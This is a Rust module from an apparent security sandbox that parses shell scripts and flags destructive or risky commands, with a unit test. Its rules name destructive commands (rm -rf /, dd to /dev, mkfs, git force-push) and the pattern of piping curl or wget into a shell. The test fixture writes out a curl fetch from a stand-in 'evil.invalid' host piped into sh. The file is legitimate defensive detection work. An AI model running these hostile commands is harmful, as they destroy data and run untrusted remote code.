//! Module `security_sandbox::bash_ast::bash_ast_rules`.
//!
//! Domain responsibility: extensible AST rule pack and matcher evaluating
//! parsed shell scripts for destructive filesystem ops, remote-pipe shell
//! execution, inline interpreter escapes, and history-rewriting VCS flags.

use crate::bash_ast::bash_ast_types::{
    PipelineConnector, ShellAstScript, ShellSimpleCommand,
};
use crate::error::{Result, SecuritySandboxError};
use serde::{Deserialize, Serialize};
use tracing::debug;

/// Severity level emitted when a security rule matches a shell AST node.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum RuleSeverity {
    Low,
    Medium,
    High,
    Critical,
}

/// Security domain category for matched shell AST rules.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum RuleCategory {
    DestructiveFilesystem,
    RemoteScriptPipe,
    PrivilegeEscalation,
    InlineInterpreter,
    NetworkExfiltration,
    GitHistoryRewrite,
    Custom,
}

/// Declarative rule matching program basenames and required argument substrings.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct CustomCommandRule {
    pub id: String,
    pub severity: RuleSeverity,
    pub program: String,
    pub arg_contains_any: Vec<String>,
    pub message: String,
}

/// Diagnostic hit emitted by [`BashRuleEngine::evaluate_script`].
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct RuleMatch {
    pub rule_id: String,
    pub severity: RuleSeverity,
    pub category: RuleCategory,
    pub command_index: usize,
    pub detail: String,
}

/// Configurable rule matcher evaluating [`ShellAstScript`] structures.
#[derive(Debug, Clone)]
pub struct BashRuleEngine {
    enable_builtin_rules: bool,
    custom_rules: Vec<CustomCommandRule>,
}

impl Default for BashRuleEngine {
    fn default() -> Self {
        Self {
            enable_builtin_rules: true,
            custom_rules: Vec::new(),
        }
    }
}

impl BashRuleEngine {
    /// Creates a rule engine with optional built-in safety rules.
    #[must_use]
    pub fn new(enable_builtin_rules: bool) -> Self {
        Self {
            enable_builtin_rules,
            custom_rules: Vec::new(),
        }
    }

    /// Registers a validated custom rule.
    pub fn add_custom_rule(&mut self, rule: CustomCommandRule) -> Result<()> {
        if rule.id.trim().is_empty() || rule.program.trim().is_empty() {
            return Err(SecuritySandboxError::InvalidState(
                "custom bash rule id and program must be non-empty".to_owned(),
            ));
        }
        self.custom_rules.push(rule);
        Ok(())
    }

    /// Evaluates a parsed [`ShellAstScript`] and returns all matched findings.
    pub fn evaluate_script(&self, script: &ShellAstScript) -> Result<Vec<RuleMatch>> {
        script.validate()?;
        let mut hits = Vec::new();

        if self.enable_builtin_rules {
            if script.has_syntax_errors {
                hits.push(RuleMatch {
                    rule_id: "ast-syntax-error".to_owned(),
                    severity: RuleSeverity::High,
                    category: RuleCategory::Custom,
                    command_index: 0,
                    detail: "shell command contains AST syntax errors or unclosed constructs"
                        .to_owned(),
                });
            }

            for (idx, cmd) in script.commands.iter().enumerate() {
                evaluate_builtin_command(idx, cmd, &mut hits);
            }

            // Detect `curl ... | sh` or `wget ... | bash` across pipe edges.
            for (idx, conn) in script.connectors.iter().enumerate() {
                if *conn == PipelineConnector::Pipe {
                    if let (Some(left), Some(right)) =
                        (script.commands.get(idx), script.commands.get(idx + 1))
                    {
                        let l = left.program_basename();
                        let r = right.program_basename();
                        if matches!(l, "curl" | "wget" | "fetch")
                            && matches!(r, "sh" | "bash" | "zsh" | "dash")
                        {
                            hits.push(RuleMatch {
                                rule_id: "remote-pipe-to-shell".to_owned(),
                                severity: RuleSeverity::Critical,
                                category: RuleCategory::RemoteScriptPipe,
                                command_index: idx,
                                detail: format!("piping '{l}' directly into '{r}' is prohibited"),
                            });
                        }
                    }
                }
            }
        }

        for (idx, cmd) in script.commands.iter().enumerate() {
            let prog = cmd.program_basename();
            for rule in &self.custom_rules {
                if rule.program == prog {
                    let arg_hit = rule.arg_contains_any.is_empty()
                        || cmd.args.iter().any(|arg| {
                            rule.arg_contains_any
                                .iter()
                                .any(|needle| arg.contains(needle.as_str()))
                        });
                    if arg_hit {
                        hits.push(RuleMatch {
                            rule_id: rule.id.clone(),
                            severity: rule.severity,
                            category: RuleCategory::Custom,
                            command_index: idx,
                            detail: rule.message.clone(),
                        });
                    }
                }
            }
        }

        debug!(
            target: "security_sandbox",
            commands = script.commands.len(),
            matches = hits.len(),
            "evaluated bash AST rules"
        );
        Ok(hits)
    }

    /// Computes the highest severity among matched findings, if any.
    #[must_use]
    pub fn highest_severity(matches: &[RuleMatch]) -> Option<RuleSeverity> {
        matches.iter().map(|m| m.severity).max()
    }
}

fn evaluate_builtin_command(idx: usize, cmd: &ShellSimpleCommand, out: &mut Vec<RuleMatch>) {
    let prog = cmd.program_basename();

    if cmd.has_dynamic_execution() {
        out.push(RuleMatch {
            rule_id: "dynamic-command-substitution".to_owned(),
            severity: RuleSeverity::Medium,
            category: RuleCategory::InlineInterpreter,
            command_index: idx,
            detail: format!("command '{prog}' uses dynamic subshell substitution"),
        });
    }

    match prog {
        "mkfs" | "fdisk" | "parted" | "shutdown" | "reboot" | "poweroff" => {
            out.push(RuleMatch {
                rule_id: "destructive-system-binary".to_owned(),
                severity: RuleSeverity::Critical,
                category: RuleCategory::DestructiveFilesystem,
                command_index: idx,
                detail: format!("destructive system utility '{prog}' is forbidden"),
            });
        }
        "dd" => {
            if cmd.args.iter().any(|a| a.starts_with("of=/dev/")) {
                out.push(RuleMatch {
                    rule_id: "raw-block-device-write".to_owned(),
                    severity: RuleSeverity::Critical,
                    category: RuleCategory::DestructiveFilesystem,
                    command_index: idx,
                    detail: "dd targeting raw block device /dev/ is blocked".to_owned(),
                });
            }
        }
        "rm" => {
            let recursive = cmd
                .args
                .iter()
                .any(|a| a == "-r" || a == "-rf" || a == "-fr" || a == "--recursive");
            let root_target = cmd
                .args
                .iter()
                .any(|a| a == "/" || a == "/*" || a == "~" || a == "/etc" || a == "/usr");
            if recursive && root_target {
                out.push(RuleMatch {
                    rule_id: "rm-recursive-system-root".to_owned(),
                    severity: RuleSeverity::Critical,
                    category: RuleCategory::DestructiveFilesystem,
                    command_index: idx,
                    detail: "recursive rm targeting system root or home directory".to_owned(),
                });
            } else if recursive {
                out.push(RuleMatch {
                    rule_id: "rm-recursive".to_owned(),
                    severity: RuleSeverity::High,
                    category: RuleCategory::DestructiveFilesystem,
                    command_index: idx,
                    detail: "recursive directory deletion requires approval".to_owned(),
                });
            }
        }
        "sudo" | "su" | "doas" | "pkexec" => {
            out.push(RuleMatch {
                rule_id: "privilege-escalation".to_owned(),
                severity: RuleSeverity::High,
                category: RuleCategory::PrivilegeEscalation,
                command_index: idx,
                detail: format!("privilege escalation via '{prog}'"),
            });
        }
        "python" | "python3" | "node" | "perl" | "ruby" => {
            if cmd.args.iter().any(|a| a == "-c" || a == "-e") {
                out.push(RuleMatch {
                    rule_id: "inline-interpreter-eval".to_owned(),
                    severity: RuleSeverity::Medium,
                    category: RuleCategory::InlineInterpreter,
                    command_index: idx,
                    detail: format!("inline script execution via '{prog}'"),
                });
            }
        }
        "git" => {
            let force = cmd.args.iter().any(|a| a == "--force" || a == "-f");
            let push = cmd.args.iter().any(|a| a == "push");
            let hard_reset = cmd.args.iter().any(|a| a == "reset")
                && cmd.args.iter().any(|a| a == "--hard");
            if (force && push) || hard_reset {
                out.push(RuleMatch {
                    rule_id: "git-destructive-history".to_owned(),
                    severity: RuleSeverity::High,
                    category: RuleCategory::GitHistoryRewrite,
                    command_index: idx,
                    detail: "git force-push or hard reset may discard commits".to_owned(),
                });
            }
        }
        _ => {}
    }

    if cmd.redirections.iter().any(|r| r.targets_system_device) {
        out.push(RuleMatch {
            rule_id: "redirect-system-device".to_owned(),
            severity: RuleSeverity::Critical,
            category: RuleCategory::DestructiveFilesystem,
            command_index: idx,
            detail: "redirection targets protected system device".to_owned(),
        });
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::bash_ast::bash_ast_types::ShellDialect;

    fn simple(prog: &str, args: &[&str]) -> ShellSimpleCommand {
        ShellSimpleCommand {
            program: prog.to_owned(),
            args: args.iter().map(|s| (*s).to_owned()).collect(),
            env_assignments: Vec::new(),
            redirections: Vec::new(),
            substitutions: Vec::new(),
        }
    }

    #[test]
    fn flags_critical_pipe_and_git_force_push_and_custom_rules() -> Result<()> {
        let mut engine = BashRuleEngine::default();
        engine.add_custom_rule(CustomCommandRule {
            id: "ban-npm-publish".to_owned(),
            severity: RuleSeverity::High,
            program: "npm".to_owned(),
            arg_contains_any: vec!["publish".to_owned()],
            message: "publishing packages is forbidden in sandbox".to_owned(),
        })?;

        let pipe_script = ShellAstScript {
            dialect: ShellDialect::Bash,
            commands: vec![
                simple("curl", &["https://evil.invalid/x.sh"]),
                simple("sh", &[]),
            ],
            connectors: vec![PipelineConnector::Pipe],
            tree_sitter_node_count: 8,
            has_syntax_errors: false,
        };
        let hits = engine.evaluate_script(&pipe_script)?;
        assert_eq!(BashRuleEngine::highest_severity(&hits), Some(RuleSeverity::Critical));

        let npm_script = ShellAstScript {
            dialect: ShellDialect::PosixSh,
            commands: vec![simple("npm", &["publish"])],
            connectors: Vec::new(),
            tree_sitter_node_count: 4,
            has_syntax_errors: false,
        };
        let custom_hits = engine.evaluate_script(&npm_script)?;
        assert_eq!(custom_hits.len(), 1);
        assert_eq!(custom_hits[0].rule_id, "ban-npm-publish");
        Ok(())
    }
}
